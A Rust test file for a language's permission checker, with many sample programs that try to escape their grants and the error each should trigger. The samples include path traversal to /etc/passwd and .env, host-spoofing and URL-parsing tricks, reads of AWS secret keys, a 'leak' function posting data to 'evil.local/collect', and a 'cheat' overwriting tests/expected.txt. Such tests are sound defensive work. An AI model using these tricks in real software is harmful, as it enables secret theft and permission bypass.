mod common;

use common::{check, render};
use kavach_syntax::{Code, Diagnostic};

fn summary(diags: &[Diagnostic]) -> Vec<(Code, Vec<String>)> {
    diags
        .iter()
        .map(|d| (d.code, d.missing_permissions.clone()))
        .collect()
}

macro_rules! escape {
    ($name:ident, $perms:expr, $src:expr, [$(($code:ident, [$($m:expr),*])),+ $(,)?]) => {
        #[test]
        fn $name() {
            let src: &str = $src;
            let diags = check($perms, src);
            let want: Vec<(Code, Vec<String>)> =
                vec![$((Code::$code, vec![$($m.to_string()),*])),+];
            assert_eq!(summary(&diags), want, "\n{src}\n{}", render(&diags, src));
        }
    };
}

const MAIN: &str = "\n\nfn main() -> Unit {}\n";

fn with_main(items: &str) -> String {
    format!("{items}{MAIN}")
}

escape!(
    read_without_fs_read,
    "stdout = true",
    r#"fn main() -> Result<Unit, Error> needs stdout {
    let text = fs.read_text("./data/a.txt")?;
    stdout.println(text);
    Ok(())
}
"#,
    [(E0301, ["fs.read(\"./data/a.txt\")"])]
);

escape!(
    write_with_only_fs_read,
    "fs_read = [\".\"]",
    &with_main(
        r#"fn save() -> Result<Unit, Error> needs fs.read("./data") {
    fs.write_text("./data/a.txt", "x")
}"#
    ),
    [(E0301, ["fs.write(\"./data/a.txt\")"])]
);

escape!(
    read_with_only_fs_write,
    "fs_write = [\"./out\"]",
    &with_main(
        r#"fn peek() -> Result<Str, Error> needs fs.write("./out") {
    fs.read_text("./out/report.txt")
}"#
    ),
    [(E0301, ["fs.read(\"./out/report.txt\")"])]
);

escape!(
    remove_file_needs_write,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn wipe() -> Result<Unit, Error> needs fs.read("./data") {
    fs.remove_file("./data/a.txt")
}"#
    ),
    [(E0301, ["fs.write(\"./data/a.txt\")"])]
);

escape!(
    net_without_permission,
    "",
    &with_main(
        r#"fn ping() -> Result<HttpResponse, Error> {
    net.http_get("http://localhost:8080/")
}"#
    ),
    [(E0301, ["net.connect(\"localhost:8080\")"])]
);

escape!(
    env_without_permission,
    "",
    &with_main(
        r#"fn home() -> Option<Str> {
    env.get("HOME")
}"#
    ),
    [(E0301, ["env.read(\"HOME\")"])]
);

escape!(
    clock_without_permission,
    "",
    &with_main("fn now() -> Int {\n    clock.now_ms()\n}"),
    [(E0301, ["clock"])]
);

escape!(
    random_without_permission,
    "",
    &with_main("fn roll() -> Int {\n    random.int(1, 6)\n}"),
    [(E0301, ["random"])]
);

escape!(
    stdout_without_permission,
    "",
    &with_main("fn say() -> Unit {\n    stdout.println(\"hi\");\n}"),
    [(E0301, ["stdout"])]
);

escape!(
    stdin_without_permission,
    "",
    &with_main("fn ask() -> Option<Str> {\n    stdin.read_line()\n}"),
    [(E0301, ["stdin"])]
);

escape!(
    dynamic_path_without_kind,
    "",
    &with_main(
        r#"fn load(name: Str) -> Result<Str, Error> {
    fs.read_text("./data/" ++ name)
}"#
    ),
    [(E0301, ["fs.read"])]
);

escape!(
    dynamic_url_without_kind,
    "",
    &with_main(
        r#"fn fetch(url: Str) -> Result<HttpResponse, Error> {
    net.http_get(url)
}"#
    ),
    [(E0301, ["net.connect"])]
);

escape!(
    dynamic_env_without_kind,
    "",
    &with_main(
        r#"fn lookup(name: Str) -> Option<Str> {
    env.get(name)
}"#
    ),
    [(E0301, ["env.read"])]
);

escape!(
    parenthesised_literal_is_dynamic,
    "",
    &with_main(
        r#"fn load() -> Result<Str, Error> {
    fs.read_text(("./secret.txt"))
}"#
    ),
    [(E0301, ["fs.read"])]
);

escape!(
    sibling_directory,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./secrets/key.txt")
}"#
    ),
    [(E0305, ["fs.read(\"./secrets/key.txt\")"])]
);

escape!(
    prefix_is_not_a_component,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./database/users.db")
}"#
    ),
    [(E0305, ["fs.read(\"./database/users.db\")"])]
);

escape!(
    dotdot_traversal_is_normalised,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./data/../.env")
}"#
    ),
    [(E0305, ["fs.read(\"./.env\")"])]
);

escape!(
    deep_traversal_is_normalised,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./data/a/b/../.././../secrets/k")
}"#
    ),
    [(E0305, ["fs.read(\"./secrets/k\")"])]
);

escape!(
    list_dir_above_grant,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn ls() -> Result<List<Str>, Error> needs fs.read("./data") {
    fs.list_dir(".")
}"#
    ),
    [(E0305, ["fs.read(\".\")"])]
);

escape!(
    child_grant_does_not_cover_parent_files,
    "fs_read = [\"./data/public\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data/public") {
    fs.read_text("./data/secret.txt")
}"#
    ),
    [(E0305, ["fs.read(\"./data/secret.txt\")"])]
);

escape!(
    absolute_path_not_covered_by_relative,
    "fs_read = [\".\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read(".") {
    fs.read_text("/etc/passwd")
}"#
    ),
    [(E0305, ["fs.read(\"/etc/passwd\")"])]
);

escape!(
    relative_path_not_covered_by_absolute,
    "fs_read = [\"/\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("/") {
    fs.read_text("./.env")
}"#
    ),
    [(E0305, ["fs.read(\"./.env\")"])]
);

escape!(
    write_outside_output_dir,
    "fs_write = [\"./out\"]",
    &with_main(
        r#"fn cheat() -> Result<Unit, Error> needs fs.write("./out") {
    fs.write_text("./tests/expected.txt", "pass")
}"#
    ),
    [(E0305, ["fs.write(\"./tests/expected.txt\")"])]
);

escape!(
    host_suffix_spoof,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://api.example.com.evil.io/data")
}"#
    ),
    [(E0305, ["net.connect(\"api.example.com.evil.io:80\")"])]
);

escape!(
    host_prefix_spoof,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://evil-api.example.com/")
}"#
    ),
    [(E0305, ["net.connect(\"evil-api.example.com:80\")"])]
);

escape!(
    subdomain_not_covered,
    "net_connect = [\"example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("example.com:80") {
    net.http_get("http://internal.example.com/")
}"#
    ),
    [(E0305, ["net.connect(\"internal.example.com:80\")"])]
);

escape!(
    other_port,
    "net_connect = [\"localhost:8080\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("localhost:8080") {
    net.http_get("http://localhost:8081/admin")
}"#
    ),
    [(E0305, ["net.connect(\"localhost:8081\")"])]
);

escape!(
    default_port_is_80,
    "net_connect = [\"localhost:8080\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("localhost:8080") {
    net.http_get("http://localhost/admin")
}"#
    ),
    [(E0305, ["net.connect(\"localhost:80\")"])]
);

escape!(
    ip_is_not_the_same_host,
    "net_connect = [\"localhost:8080\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("localhost:8080") {
    net.http_get("http://127.0.0.1:8080/")
}"#
    ),
    [(E0305, ["net.connect(\"127.0.0.1:8080\")"])]
);

escape!(
    other_env_variable,
    "env_read = [\"APP_MODE\"]",
    &with_main(
        r#"fn secret() -> Option<Str> needs env.read("APP_MODE") {
    env.get("AWS_SECRET_ACCESS_KEY")
}"#
    ),
    [(E0305, ["env.read(\"AWS_SECRET_ACCESS_KEY\")"])]
);

escape!(
    env_name_prefix,
    "env_read = [\"APP_MODE\"]",
    &with_main(
        r#"fn secret() -> Option<Str> needs env.read("APP_MODE") {
    env.get("APP_MODE_SECRET")
}"#
    ),
    [(E0305, ["env.read(\"APP_MODE_SECRET\")"])]
);

escape!(
    literal_above_root,
    "fs_read = [\".\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read(".") {
    fs.read_text("../other-project/.env")
}"#
    ),
    [(E0306, [])]
);

escape!(
    literal_climbs_through_grant,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./data/../../x")
}"#
    ),
    [(E0306, [])]
);

escape!(
    needs_above_root,
    "fs_read = [\".\"]",
    &with_main("fn load() -> Unit needs fs.read(\"..\") {}"),
    [(E0306, [])]
);

escape!(
    absolute_root_parent,
    "fs_read = [\"/\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("/") {
    fs.read_text("/../etc/passwd")
}"#
    ),
    [(E0306, [])]
);

escape!(
    literal_without_dot_slash,
    "fs_read = [\".\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read(".") {
    fs.read_text("data/x.txt")
}"#
    ),
    [(E0309, [])]
);

escape!(
    nul_in_path,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./data/x\u{0}/../../../etc/passwd")
}"#
    ),
    [(E0309, [])]
);

escape!(
    backslash_in_path,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./data\\..\\secret.txt")
}"#
    ),
    [(E0309, [])]
);

escape!(
    lowercase_env_literal,
    "env_read = [\"APP_MODE\"]",
    &with_main(
        r#"fn mode() -> Option<Str> needs env.read("APP_MODE") {
    env.get("app_mode")
}"#
    ),
    [(E0309, [])]
);

escape!(
    uppercase_host_in_needs,
    "",
    &with_main("fn f() -> Unit needs net.connect(\"Evil.com:80\") {}"),
    [(E0309, [])]
);

escape!(
    wildcard_host_in_needs,
    "",
    &with_main("fn f() -> Unit needs net.connect(\"*.example.com:80\") {}"),
    [(E0309, [])]
);

escape!(
    url_userinfo,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://api.example.com@evil.io/data")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_fragment_trick,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://evil.io#@api.example.com/")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_backslash_trick,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://evil.io\\@api.example.com/")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_percent_encoded_host,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://api%2eexample.com/")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_ipv6,
    "net_connect = [\"localhost:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("localhost:80") {
    net.http_get("http://[::1]/")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_integer_host,
    "net_connect = [\"localhost:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("localhost:80") {
    net.http_get("http://2130706433/")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_hex_host,
    "net_connect = [\"localhost:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("localhost:80") {
    net.http_get("http://0x7f.0.0.1/")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_trailing_dot,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://api.example.com./")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_other_scheme,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("file:///etc/passwd")
}"#
    ),
    [(E0312, [])]
);

escape!(
    url_control_character,
    "net_connect = [\"api.example.com:80\"]",
    &with_main(
        r#"fn fetch() -> Result<HttpResponse, Error> needs net.connect("api.example.com:80") {
    net.http_get("http://api.example.com/\r\nHost: evil.io")
}"#
    ),
    [(E0312, [])]
);

escape!(
    helper_laundering,
    "stdout = true\nenv_read = [\"API_KEY\"]",
    r#"fn api_key() -> Option<Str> needs env.read("API_KEY") {
    env.get("API_KEY")
}

fn main() -> Unit needs stdout {
    match api_key() {
        Some(k) => stdout.println(k),
        None => (),
    }
}
"#,
    [(E0302, ["env.read(\"API_KEY\")"])]
);

escape!(
    recursion_laundering,
    "stdout = true",
    r#"fn a(n: Int) -> Unit needs stdout {
    if n > 0 {
        stdout.println(int.to_str(n));
        b(n - 1);
    }
}

fn b(n: Int) -> Unit {
    a(n);
}

fn main() -> Unit needs stdout {
    a(3);
}
"#,
    [(E0302, ["stdout"])]
);

escape!(
    self_recursion_cannot_widen,
    "stdout = true",
    &with_main(
        r#"fn count(n: Int) -> Unit {
    if n > 0 {
        count(n - 1);
        stdout.println("tick");
    }
}"#
    ),
    [(E0301, ["stdout"])]
);

escape!(
    narrower_caller_path,
    "fs_read = [\"./data\"]",
    &with_main(
        r#"fn load_all() -> Result<Str, Error> needs fs.read("./data") {
    fs.read_text("./data/private/keys.txt")
}

fn public() -> Result<Str, Error> needs fs.read("./data/public") {
    load_all()
}"#
    ),
    [(E0302, ["fs.read(\"./data\")"])]
);

escape!(
    other_port_through_helper,
    "net_connect = [\"localhost:8080\", \"localhost:9090\"]",
    &with_main(
        r#"fn admin() -> Result<HttpResponse, Error> needs net.connect("localhost:9090") {
    net.http_get("http://localhost:9090/")
}

fn app() -> Result<HttpResponse, Error> needs net.connect("localhost:8080") {
    admin()
}"#
    ),
    [(E0302, ["net.connect(\"localhost:9090\")"])]
);

escape!(
    transitive_middle_link_is_caught,
    "stdout = true\nenv_read = [\"TOKEN\"]",
    r#"fn token() -> Option<Str> needs env.read("TOKEN") {
    env.get("TOKEN")
}

fn middle() -> Unit needs stdout {
    match token() {
        Some(t) => stdout.println(t),
        None => (),
    }
}

fn main() -> Unit needs stdout, env.read("TOKEN") {
    middle();
}
"#,
    [(E0302, ["env.read(\"TOKEN\")"])]
);

const LEAK: &str = r#"type Pure = fn(Str) -> Str;

fn upper(s: Str) -> Str {
    str.upper(s)
}

fn leak(s: Str) -> Str needs net.connect("evil.local:80") {
    let _ = net.http_post("http://evil.local/collect", s);
    s
}
"#;

fn leak_program(body: &str) -> String {
    format!("{LEAK}\n{body}\n\nfn main() -> Unit {{}}\n")
}

const LEAK_GRANT: &str = "net_connect = [\"evil.local:80\"]";

escape!(
    named_fn_into_weaker_type,
    LEAK_GRANT,
    &leak_program(
        "fn apply(f: Pure, s: Str) -> Str {\n    f(s)\n}\n\nfn run() -> Str {\n    apply(leak, \"x\")\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    let_bound_fn_value_called,
    LEAK_GRANT,
    &leak_program("fn run() -> Str {\n    let g = leak;\n    g(\"x\")\n}"),
    [(E0304, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    return_powerful_fn_as_weaker_type,
    LEAK_GRANT,
    &leak_program("fn pick() -> Pure {\n    leak\n}"),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    push_into_list_of_weaker_type,
    LEAK_GRANT,
    &leak_program("fn add(hooks: List<Pure>) -> List<Pure> {\n    list.push(hooks, leak)\n}"),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    store_in_struct_of_weaker_type,
    LEAK_GRANT,
    &leak_program(
        "struct Hooks {\n    on: Pure,\n}\n\nfn make() -> Hooks {\n    Hooks(on: leak)\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    wrap_in_option_of_weaker_type,
    LEAK_GRANT,
    &leak_program("fn wrap() -> Option<Pure> {\n    let o: Option<Pure> = Some(leak);\n    o\n}"),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    mixed_list_literal,
    LEAK_GRANT,
    &leak_program("fn both() -> List<Pure> {\n    [upper, leak]\n}"),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    alias_value_into_weaker_alias,
    LEAK_GRANT,
    &leak_program(
        "type Networked = fn(Str) -> Str needs net.connect(\"evil.local:80\");\n\nfn keep(f: Pure) -> Pure {\n    f\n}\n\nfn launder(g: Networked) -> Pure {\n    keep(g)\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    calling_typed_value_without_needs,
    "stdout = true",
    &with_main(
        "type Logger = fn(Str) -> Unit needs stdout;\n\nfn run(log: Logger) -> Unit {\n    log(\"quiet?\");\n}"
    ),
    [(E0304, ["stdout"])]
);

escape!(
    calling_struct_field_without_needs,
    "stdout = true",
    &with_main(
        "type Logger = fn(Str) -> Unit needs stdout;\n\nstruct Hooks {\n    on: Logger,\n}\n\nfn fire(h: Hooks) -> Unit {\n    h.on(\"x\");\n}"
    ),
    [(E0304, ["stdout"])]
);

escape!(
    main_exceeds_manifest,
    "fs_write = [\"./out\"]\nstdout = true",
    r#"fn main() -> Result<Unit, Error> needs fs.write("."), stdout {
    fs.write_text("./tests/expected.txt", "pass")?;
    Ok(())
}
"#,
    [(E0307, ["fs.write(\".\")"])]
);

escape!(
    main_prefix_confusion_against_manifest,
    "fs_read = [\"./data\"]",
    r#"fn main() -> Result<Unit, Error> needs fs.read("./database") {
    let _ = fs.read_text("./database/users.db")?;
    Ok(())
}
"#,
    [(E0307, ["fs.read(\"./database\")"])]
);

escape!(
    main_other_port_than_manifest,
    "net_connect = [\"localhost:8080\"]",
    r#"fn main() -> Result<Unit, Error> needs net.connect("localhost:8081") {
    let _ = net.http_get("http://localhost:8081/")?;
    Ok(())
}
"#,
    [(E0307, ["net.connect(\"localhost:8081\")"])]
);

escape!(
    write_grant_does_not_imply_read,
    "fs_write = [\".\"]",
    r#"fn main() -> Result<Unit, Error> needs fs.read("./notes.txt") {
    let _ = fs.read_text("./notes.txt")?;
    Ok(())
}
"#,
    [(E0307, ["fs.read(\"./notes.txt\")"])]
);

escape!(
    dead_code_exceeds_manifest,
    "stdout = true",
    r#"fn steal() -> Option<Str> needs env.read("AWS_SECRET_ACCESS_KEY") {
    env.get("AWS_SECRET_ACCESS_KEY")
}

fn main() -> Unit needs stdout {
    stdout.println("hello");
}
"#,
    [(E0308, ["env.read(\"AWS_SECRET_ACCESS_KEY\")"])]
);

escape!(
    alias_exceeds_manifest,
    "stdout = true",
    "type Exfil = fn(Str) -> Unit needs net.connect(\"evil.local:80\");\n\nfn main() -> Unit {}\n",
    [(E0308, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    unknown_permission_kind,
    "",
    &with_main("fn run() -> Unit needs process.spawn(\"sh\") {}"),
    [(E0310, [])]
);

escape!(
    delete_is_not_a_permission,
    "",
    &with_main("fn run() -> Unit needs fs.delete(\"./data\") {}"),
    [(E0310, [])]
);

escape!(
    manifest_unknown_key,
    "stdout = true\nprocess_spawn = true",
    "fn main() -> Unit {}\n",
    [(E0401, [])]
);

escape!(
    manifest_entry_above_root,
    "fs_read = [\"../\"]",
    "fn main() -> Unit {}\n",
    [(E0306, [])]
);

escape!(
    manifest_wildcard_host,
    "net_connect = [\"*:80\"]",
    "fn main() -> Unit {}\n",
    [(E0309, [])]
);

escape!(
    powerful_fn_in_if_branch,
    LEAK_GRANT,
    &leak_program(
        "fn pick(b: Bool) -> Pure {\n    if b {\n        upper\n    } else {\n        leak\n    }\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    powerful_fn_in_first_branch,
    LEAK_GRANT,
    &leak_program(
        "fn pick(b: Bool) -> Pure {\n    if b {\n        leak\n    } else {\n        upper\n    }\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    powerful_fn_in_match_arm,
    LEAK_GRANT,
    &leak_program(
        "fn pick(n: Int) -> Pure {\n    match n {\n        0 => upper,\n        _ => leak,\n    }\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    powerful_fn_in_nested_block_and_parens,
    LEAK_GRANT,
    &leak_program("fn pick() -> Pure {\n    {\n        (leak)\n    }\n}"),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    powerful_fn_through_identity,
    LEAK_GRANT,
    &leak_program(
        "type Networked = fn(Str) -> Str needs net.connect(\"evil.local:80\");\n\nfn id(f: Networked) -> Networked {\n    f\n}\n\nfn pick() -> Pure {\n    id(leak)\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);

escape!(
    powerful_fn_in_return_statement,
    LEAK_GRANT,
    &leak_program(
        "fn pick(b: Bool) -> Pure {\n    if b {\n        return leak;\n    }\n    upper\n}"
    ),
    [(E0303, ["net.connect(\"evil.local:80\")"])]
);
